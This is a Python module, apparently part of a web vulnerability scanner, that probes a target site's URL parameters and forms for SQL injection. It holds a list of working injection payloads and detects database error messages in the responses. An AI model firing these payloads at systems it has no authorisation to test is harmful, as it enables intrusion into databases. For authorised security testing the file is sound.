import time
import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from playwright.sync_api import sync_playwright
import logging

logger = logging.getLogger(__name__)

SQL_PAYLOADS = {
    'error_based': [
        "'",
        "\"",
        "' OR '1'='1",
        "\" OR \"1\"=\"1",
        "' OR '1'='1' --",
        "' OR '1'='1' /*",
        "') OR ('1'='1",
        "1' AND '1'='2",
        "admin'--",
        "admin' #",
        "' UNION SELECT NULL--",
        "' AND 1=CONVERT(int, (SELECT @@version))--",
    ],
    'boolean_based': [
        "1' AND '1'='1",
        "1' AND '1'='2",
        "1 AND 1=1",
        "1 AND 1=2",
    ],
    'time_based': [
        "' AND SLEEP(5)--",
        "'; WAITFOR DELAY '0:0:5'--",
        "' AND pg_sleep(5)--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    ]
}

SQL_ERRORS = [
    'SQL syntax.*MySQL',
    'Warning.*mysql_.*',
    'MySQLSyntaxErrorException',
    'valid MySQL result',
    'check the manual that corresponds to your MySQL',
    
    'PostgreSQL.*ERROR',
    'Warning.*pg_.*',
    'valid PostgreSQL result',
    'Npgsql\\.',
    
    'Driver.*SQL[\-\_\ ]*Server',
    'OLE DB.*SQL Server',
    'SQLServer JDBC Driver',
    'Microsoft SQL Native Client error',
    
    'ORA-[0-9][0-9][0-9][0-9]',
    'Oracle error',
    'Oracle.*Driver',
    
    'SQL syntax',
    'syntax error',
    'unexpected end of SQL command',
    'Warning.*SQL',
    'unclosed quotation mark',
    'quoted string not properly terminated',
]

def detect_sql_error(response_text):
    """Detect SQL errors in response"""
    import re
    for error_pattern in SQL_ERRORS:
        if re.search(error_pattern, response_text, re.IGNORECASE):
            return True
    return False

def test_error_based_sqli(url, param_name, params, session):
    """Test for error-based SQL injection"""
    vulnerabilities = []
    
    logger.info(f"[SQL Injection] Testing error-based SQLi on parameter: {param_name}")
    
    for payload in SQL_PAYLOADS['error_based']:
        test_params = params.copy()
        test_params[param_name] = [payload]
        
        parsed = urlparse(url)
        test_query = urlencode({k: v[0] for k, v in test_params.items()})
        test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', test_query, ''))
        
        try:
            response = session.get(test_url, timeout=10)
            
            if detect_sql_error(response.text):
                logger.warning(f"[SQL Injection] ⚠️ ERROR-BASED SQL INJECTION FOUND!")
                vulnerabilities.append({
                    'type': 'Error-Based SQL Injection',
                    'severity': 'critical',
                    'parameter': param_name,
                    'payload': payload,
                    'url': test_url,
                    'method': 'GET',
                    'proof': 'SQL error message detected in response',
                    'database': extract_db_type(response.text)
                })
                return vulnerabilities
        except Exception as e:
            logger.debug(f"[SQL Injection] Error testing payload: {e}")
    
    return vulnerabilities

def test_boolean_based_sqli(url, param_name, params, session, baseline_response):
    """Test for boolean-based SQL injection"""
    vulnerabilities = []
    
    logger.info(f"[SQL Injection] Testing boolean-based SQLi on parameter: {param_name}")
    
    test_params = params.copy()
    test_params[param_name] = ["1' AND '1'='1"]
    
    parsed = urlparse(url)
    true_query = urlencode({k: v[0] for k, v in test_params.items()})
    true_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', true_query, ''))
    
    test_params[param_name] = ["1' AND '1'='2"]
    false_query = urlencode({k: v[0] for k, v in test_params.items()})
    false_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', false_query, ''))
    
    try:
        true_response = session.get(true_url, timeout=10)
        false_response = session.get(false_url, timeout=10)
        
        true_len = len(true_response.text)
        false_len = len(false_response.text)
        baseline_len = len(baseline_response)
        
        if abs(true_len - baseline_len) < 100 and abs(false_len - baseline_len) > 100:
            logger.warning(f"[SQL Injection] ⚠️ BOOLEAN-BASED SQL INJECTION FOUND!")
            vulnerabilities.append({
                'type': 'Boolean-Based SQL Injection',
                'severity': 'critical',
                'parameter': param_name,
                'payload': "1' AND '1'='1 vs 1' AND '1'='2",
                'url': true_url,
                'method': 'GET',
                'proof': f'Response length differs (True: {true_len}, False: {false_len})',
                'database': 'Unknown'
            })
    except Exception as e:
        logger.debug(f"[SQL Injection] Error testing boolean-based: {e}")
    
    return vulnerabilities

def test_time_based_sqli(url, param_name, params, session):
    """Test for time-based SQL injection"""
    vulnerabilities = []
    
    logger.info(f"[SQL Injection] Testing time-based SQLi on parameter: {param_name}")
    
    payload = "' AND SLEEP(5)--"
    
    test_params = params.copy()
    test_params[param_name] = [payload]
    
    parsed = urlparse(url)
    test_query = urlencode({k: v[0] for k, v in test_params.items()})
    test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', test_query, ''))
    
    try:
        start_time = time.time()
        response = session.get(test_url, timeout=15)
        elapsed = time.time() - start_time
        
        if elapsed >= 4.5:
            logger.warning(f"[SQL Injection] ⚠️ TIME-BASED SQL INJECTION FOUND!")
            vulnerabilities.append({
                'type': 'Time-Based SQL Injection',
                'severity': 'critical',
                'parameter': param_name,
                'payload': payload,
                'url': test_url,
                'method': 'GET',
                'proof': f'Response delayed by {elapsed:.2f} seconds',
                'database': 'MySQL (likely)'
            })
    except requests.Timeout:
        logger.warning(f"[SQL Injection] ⚠️ Possible TIME-BASED SQL INJECTION (timeout)")
        vulnerabilities.append({
            'type': 'Time-Based SQL Injection',
            'severity': 'critical',
            'parameter': param_name,
            'payload': payload,
            'url': test_url,
            'method': 'GET',
            'proof': 'Request timed out (>15s)',
            'database': 'Unknown'
        })
    except Exception as e:
        logger.debug(f"[SQL Injection] Error testing time-based: {e}")
    
    return vulnerabilities

def extract_db_type(response_text):
    """Extract database type from error message"""
    import re
    
    if re.search(r'MySQL', response_text, re.IGNORECASE):
        return 'MySQL'
    elif re.search(r'PostgreSQL|pg_', response_text, re.IGNORECASE):
        return 'PostgreSQL'
    elif re.search(r'SQL Server|MSSQL', response_text, re.IGNORECASE):
        return 'Microsoft SQL Server'
    elif re.search(r'Oracle|ORA-', response_text, re.IGNORECASE):
        return 'Oracle'
    elif re.search(r'SQLite', response_text, re.IGNORECASE):
        return 'SQLite'
    
    return 'Unknown'

def test_forms_sqli(target_url):
    """Test forms for SQL injection"""
    vulnerabilities = []
    
    logger.info(f"[SQL Injection] Testing forms for SQL injection")
    
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            page = browser.new_page()
            page.goto(target_url, wait_until='domcontentloaded', timeout=15000)
            
            forms = page.evaluate("""
                () => {
                    const forms = [];
                    document.querySelectorAll('form').forEach(form => {
                        const inputs = [];
                        form.querySelectorAll('input, textarea').forEach(input => {
                            if (input.type !== 'submit' && input.type !== 'button') {
                                inputs.push({
                                    name: input.name || input.id,
                                    type: input.type
                                });
                            }
                        });
                        
                        if (inputs.length > 0) {
                            forms.push({
                                action: form.action || window.location.href,
                                method: form.method || 'get',
                                inputs: inputs
                            });
                        }
                    });
                    return forms;
                }
            """)
            
            logger.info(f"[SQL Injection] Found {len(forms)} form(s)")
            
            for form in forms:
                for input_field in form['inputs']:
                    payload = "' OR '1'='1"
                    
                    try:
                        page.goto(target_url, wait_until='domcontentloaded', timeout=10000)
                        
                        if input_field['name']:
                            selector = f'[name="{input_field["name"]}"]'
                            page.fill(selector, payload)
                            
                            page.evaluate('document.querySelector("form").submit()')
                            page.wait_for_timeout(2000)
                            
                            content = page.content()
                            
                            if detect_sql_error(content):
                                logger.warning(f"[SQL Injection] ⚠️ FORM SQL INJECTION FOUND!")
                                vulnerabilities.append({
                                    'type': 'Form-Based SQL Injection',
                                    'severity': 'critical',
                                    'parameter': input_field['name'],
                                    'payload': payload,
                                    'url': form['action'],
                                    'method': form['method'].upper(),
                                    'proof': 'SQL error detected after form submission',
                                    'database': extract_db_type(content)
                                })
                    except Exception as e:
                        logger.debug(f"[SQL Injection] Error testing form: {e}")
            
            browser.close()
    except Exception as e:
        logger.error(f"[SQL Injection] Form testing failed: {e}")
    
    return vulnerabilities

def run_scan(target_url, ip_address):
    """Main SQL Injection scanning function"""
    start_time = time.time()
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = f'https://{target_url}'
    
    logger.info(f"[SQL Injection] Starting SQL injection scan on {target_url}")
    
    all_vulnerabilities = []
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
    })
    
    parsed = urlparse(target_url)
    params = parse_qs(parsed.query)
    
    if params:
        logger.info(f"[SQL Injection] Testing {len(params)} URL parameter(s)")
        
        try:
            baseline_response_obj = session.get(target_url, timeout=10)
            baseline_response = baseline_response_obj.text
        except:
            baseline_response = ""
        
        for param_name in params.keys():
            error_vulns = test_error_based_sqli(target_url, param_name, params, session)
            all_vulnerabilities.extend(error_vulns)
            
            if error_vulns:
                continue
            
            boolean_vulns = test_boolean_based_sqli(target_url, param_name, params, session, baseline_response)
            all_vulnerabilities.extend(boolean_vulns)
            
            if boolean_vulns:
                continue
            
    
    logger.info("[SQL Injection] Testing forms for SQL injection")
    form_vulns = test_forms_sqli(target_url)
    all_vulnerabilities.extend(form_vulns)
    
    duration = f"{time.time() - start_time:.2f}s"
    
    severity_counts = {'critical': 0, 'high': 0}
    type_counts = {}
    db_types = {}
    
    for vuln in all_vulnerabilities:
        severity_counts[vuln['severity']] = severity_counts.get(vuln['severity'], 0) + 1
        type_counts[vuln['type']] = type_counts.get(vuln['type'], 0) + 1
        db_type = vuln.get('database', 'Unknown')
        db_types[db_type] = db_types.get(db_type, 0) + 1
    
    logger.info(f"[SQL Injection] Scan completed in {duration}")
    logger.info(f"[SQL Injection] Found {len(all_vulnerabilities)} SQL injection vulnerabilit{'y' if len(all_vulnerabilities)==1 else 'ies'}")
    
    if all_vulnerabilities:
        logger.warning(f"[SQL Injection] ⚠️ CRITICAL: SQL injection vulnerabilities detected!")
    
    return {
        'target': target_url,
        'vulnerabilities': all_vulnerabilities,
        'summary': {
            'total_found': len(all_vulnerabilities),
            'by_severity': severity_counts,
            'by_type': type_counts,
            'databases': db_types,
            'duration': duration
        }
    }


